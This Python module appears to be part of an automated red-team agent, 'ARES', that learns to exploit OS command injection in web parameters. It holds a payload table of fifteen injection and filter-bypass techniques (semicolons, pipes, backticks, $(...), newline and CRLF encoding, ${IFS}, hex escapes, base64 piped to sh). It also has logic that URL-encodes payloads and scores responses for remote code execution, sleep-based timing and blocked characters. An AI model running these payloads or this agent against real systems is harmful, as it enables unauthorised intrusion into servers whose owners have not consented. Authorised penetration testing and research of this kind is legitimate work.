"""ARES - Command Injection Specialist
Masters all forms of OS command injection through web parameters.
Knows when to use semicolons, pipes, backticks, dollar-sign parentheses,
newlines, and URL encoding to bypass filters.

State space: ~300 states (5 dimensions)
Action space: 15 techniques
"""

from __future__ import annotations
import urllib.parse
from typing import Optional

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)


class CMDiSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'cmdi'
    SPECIALIST_NAME = 'Command Injection'
    ATTACK_CLASS = 'command_injection'

    AVAILABLE_ACTIONS = [
        'semicolon_inject',     # ; id
        'pipe_inject',          # | id
        'double_pipe',          # || id
        'ampersand_inject',     # & id
        'double_ampersand',     # && id
        'backtick_inject',      # `id`
        'dollar_paren',         # $(id)
        'newline_inject',       # %0aid
        'crlf_inject',          # %0d%0aid
        'env_var_inject',       # ${IFS} based
        'wildcard_inject',      # /bin/i?  /bin/[i]d
        'concatenation',        # i''d  i""d
        'hex_encode',           # $'\x69\x64'
        'base64_wrap',          # echo aWQ=|base64 -d|sh
        'probe_filter',         # detect what chars are blocked
    ]

    SEED_PAYLOADS = [
        'id', '; id', '| id', '$(id)', '`id`', '\nid', '%0aid',
        '|| id', '& id', '&& id', '; sleep 5', '| sleep 5',
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'semicolon_inject': '; id',
        'pipe_inject': '| id',
        'double_pipe': '|| id',
        'ampersand_inject': '& id',
        'double_ampersand': '&& id',
        'backtick_inject': '`id`',
        'dollar_paren': '$(id)',
        'newline_inject': '%0aid',
        'crlf_inject': '%0d%0aid',
        'env_var_inject': ';${IFS}id',
        'wildcard_inject': '/bin/i?',
        'concatenation': "i''d",
        'hex_encode': "$'\\x69\\x64'",
        'base64_wrap': 'echo aWQ=|base64 -d|sh',
        'probe_filter': 'aaa',
    }

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        filter_type = self._detect_filter_level(ctx)
        encoding = self._best_encoding(ctx)
        os_fam = self._detect_os(ctx)
        param = self._classify_param(ctx)
        resp = self._classify_response(ctx)
        return f'f{filter_type}_e{encoding}_o{os_fam}_p{param}_r{resp}'

    def _detect_filter_level(self, ctx: AttackContext) -> str:
        blocked = self.specialty_knowledge.get('blocked_chars', [])
        n = len(blocked)
        if n == 0: return 'none'
        if n <= 2: return 'basic'
        if n <= 4: return 'moderate'
        return 'heavy'

    def _best_encoding(self, ctx: AttackContext) -> str:
        return self.specialty_knowledge.get('best_encoding', 'raw')

    def _detect_os(self, ctx: AttackContext) -> str:
        banners = ctx.banners or {}
        headers = ctx.headers or {}
        combined = str(banners) + str(headers)
        if 'windows' in combined.lower() or 'iis' in combined.lower():
            return 'win'
        return 'nix'

    def _classify_param(self, ctx: AttackContext) -> str:
        params = ctx.params or []
        if not params:
            return 'unk'
        exec_params = ['cmd', 'exec', 'command', 'run', 'action', 'do']
        for p in params:
            if any(e in p.lower() for e in exec_params):
                return 'exec'
        file_params = ['file', 'path', 'page', 'include']
        for p in params:
            if any(f in p.lower() for f in file_params):
                return 'file'
        return 'gen'

    def _classify_response(self, ctx: AttackContext) -> str:
        last = self.attack_history[-1] if self.attack_history else None
        if not last:
            return 'unk'
        if last.fitness_score >= 0.9:
            return 'rce'
        if last.fitness_score >= 0.5:
            return 'err'
        if last.fitness_score >= 0.2:
            return 'blk'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, 'id')

        # Apply encoding if needed
        best_enc = self.specialty_knowledge.get('best_encoding')
        if best_enc == 'url':
            base = urllib.parse.quote(base)
        elif best_enc == 'double_url':
            base = urllib.parse.quote(urllib.parse.quote(base))

        # Check if evolution found a better variant
        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        param = ctx.params[0] if ctx.params else 'cmd'
        return Payload(
            type='cmdi', technique=technique, raw=base,
            target=ctx.target, param_name=param,
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        result = SpecialistResult()

        # RCE detection
        if 'uid=' in body and 'gid=' in body:
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # Command output indicators
        if any(w in body for w in ['www-data', 'apache', 'nobody', 'root']):
            result.fitness_score = 0.9
            result.reward = 8.0
            result.success = True
            return result

        # Time-based detection (sleep worked)
        duration = response.get('duration', 0)
        if duration > 4.5:
            result.fitness_score = 0.85
            result.reward = 7.0
            result.learned_facts['time_based_works'] = True
            return result

        # Error with path disclosure
        if status == 500 or 'error' in body.lower():
            result.fitness_score = 0.4
            result.reward = 1.0
            if '/var/www' in body or '/usr/' in body:
                result.fitness_score = 0.5
                result.learned_facts['path_disclosed'] = True

        # WAF/filter block detection
        if any(w in body.lower() for w in ['blocked', 'forbidden', 'denied', 'filtered']):
            result.fitness_score = 0.2
            result.reward = -0.5
            result.learned_facts.setdefault('blocked_chars', [])

        # No useful response
        if result.fitness_score == 0:
            result.reward = -1.0

        return result
